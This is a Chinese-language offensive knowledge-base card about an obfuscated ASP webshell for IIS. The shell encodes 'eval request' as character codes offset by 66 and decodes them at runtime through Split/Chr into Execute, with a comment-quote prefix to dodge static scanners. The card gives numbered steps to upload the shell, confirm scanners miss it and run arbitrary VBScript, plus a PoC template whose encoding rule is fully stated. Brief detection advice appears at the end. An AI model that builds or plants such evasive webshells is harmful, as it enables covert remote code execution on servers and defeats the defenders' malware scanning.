---
id: web-dotnet-iis-asp-webshell-chr-offset-percent-decode-execute-bypass
title: ASP 一句话用 Chr 偏移编码（%167%184…）+ Function 逐段解码 + Execute，配合 <!--"--> 绕过查杀器通用模式并覆盖 8 款 Webshell 查杀工具/平台
type: scenario
domain: web
path: web/dotnet/iis
technique: asp-webshell-chr-offset-encoded-execute-scanner-bypass
tags:
- web
- asp
- iis
- webshell
- av-evasion
- obfuscation
- encoding
- defense-evasion
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1459
  verified_at: '2026-12-21T06:25:48+08:00'
  notes: 已对照原文与图13核对：bypass-all.asp 的 <%<!--"--> + eXecUTe(fun("%167%184...%107")) + Split/Chr(x-66) 解码与原文一致（已验算 %167%184%163%174%98 解码为 eval request）；『可绕过原文测试的 8 款查杀工具/平台』与图13 多平台静态扫描截图、原文未给客户端执行回显的说明一致；查杀产品名/作者名未入卡；domain=web 与 path 首段一致；与既有 execute-obfuscation 卡机制不同，--force 理由成立。
url: /docs/web/dotnet/iis/web-dotnet-iis-asp-webshell-chr-offset-percent-decode-execute-bypass/
draft: false
kb_aliases:
- ASP Chr 偏移编码免杀
- '%167%184 编码一句话'
- Split Chr 解码绕过
- ASP 字节偏移编码 webshell
- bypass-all asp
---

## 一句话结论

把要执行的 `eval request("密码")` 每个字符的 ASCII 值加 66 后用 `%` 分隔写成数字串（`%167%184%163%…`），脚本内定义 `Function fun(Str)` 用 `Split(Str,"%")` 循环 `fun=fun&Chr(Str(x)-66)` 逐段还原，再由 `eXecUTe(fun("…"))` 动态执行，开头加 `<!--"-->` / `<%<!--"-->` 干扰。原文的 bypass-all.asp 以这个组合绕过目标查杀器的“通用模式”（同类事件技巧在该模式下失效），并称可绕过原文测试的全部 8 款 Webshell 查杀工具/平台。

## 原理

- 静态查杀在源码里找 `eval`、`execute`、`request` 等关键字以及 `Execute(request(...))` 连续模式。本方案源码里只有大小写混写的 `eXecUTe(fun("..."))` 和一段 `%` 分隔的数字串，真正的 `eval request("密码")` 在运行时由 `fun` 还原。
- 编码规则：每个字符取 ASCII + 66，用 `%` 连接。以 `%167%184%163%174%98…` 为例，`Chr(167-66)`='e'、`Chr(184-66)`='v'、`Chr(163-66)`='a'、`Chr(174-66)`='l'、`Chr(98-66)`=空格 …… 解码结果即 `eval request("<密码>")`。
- 解码函数：`Split(Str,"%")` 以 `%` 切分（首段为空串）；`For x=1 To Ubound(Str)` 逐段 `Chr(Str(x)-66)`，利用 VBScript 函数名赋值的递归累加 `fun=fun&…` 拼回明文。
- 开头 `<!--"-->`（或直接 `<%<!--"-->`）沿用“HTML 注释夹双引号”的解析缺陷继续干扰查杀器。
- 原文图 13 是该脚本在多款查杀工具/在线平台上的扫描结果截图（均未报“网页木马”）。
- 边界：只对付静态特征类查杀；做语法级分析或能模拟 `fun` 解码的检测仍可识别。原文未给客户端执行回显截图，“覆盖 8 款”的结论来自静态扫描截图。

## 触发条件

- IIS 经典 ASP 站点，可写入 .asp 到可执行目录。
- 目标查杀器以静态特征匹配为主（包括其“通用模式”）。
- 攻击者能请求该脚本并提供执行代码。

## 利用步骤

1. 选定要执行的 VBScript 语句（如 `eval request("密码")`）。
2. 逐字符取 ord+66，用 `%` 连接成数字串。
3. 构造脚本：`<%<!--"-->` + `eXecUTe(fun("<数字串>"))` + `Function fun(Str)` 解码函数。
4. 上传到 ASP 目录；用查杀器复扫确认不报。
5. 客户端带密码参数请求，执行任意 VBScript。

## PoC

```asp
<%<!--"-->
eXecUTe(fun("PERCENT_ENCODED_STRING"))

Function fun(Str)
    Str = Split(Str,"%")
    For x=1 To Ubound(Str)
        fun=fun&Chr(Str(x)-66)
    Next
End Function
%>
```

`PERCENT_ENCODED_STRING` 是原文的 `%` 分隔数字串：以 `%167%184%163%174%98` 开头、`%100%107` 结尾，逐段减 66 后还原为 `eval request("<密码>")`；原文变量名/密码为作者 ID，此处不逐字复制。

## 变体与关联

- 类事件 eval 绕过（极限模式）：[[web-dotnet-iis-asp-webshell-class-event-eval-bypass]]。
- `<!--"-->` 注释夹双引号绕过：[[web-dotnet-iis-asp-webshell-html-comment-quote-fuzz-bypass]]。
- `'%>` 截断 + `<%%>` 垃圾填充绕过：[[web-dotnet-iis-asp-webshell-quote-tag-truncation-garbage-fill-bypass]]。
- ScriptControl COM 方案（同样覆盖 8 款）：[[web-dotnet-iis-asp-scriptcontrol-createobject-addobject-webshell]]。
- 已有通用 ASP 免杀卡：[[web-dotnet-iis-asp-webshell-execute-obfuscation]]。
- 同族编码手法：`Chr()` 与 `&` 拼接字符串动态构造执行语句（常见变体）。

## 检测与防御

- 检测规则识别“Split(…)+Chr(…-常数)+函数递归拼接”模式，并支持简单模拟解码后再匹配。
- 语法级/数据流分析（Request → Execute/Eval）替代关键字正则。
- Web 目录禁止写脚本；移除不需要的 asp.dll 映射；文件完整性与异常脚本监控。
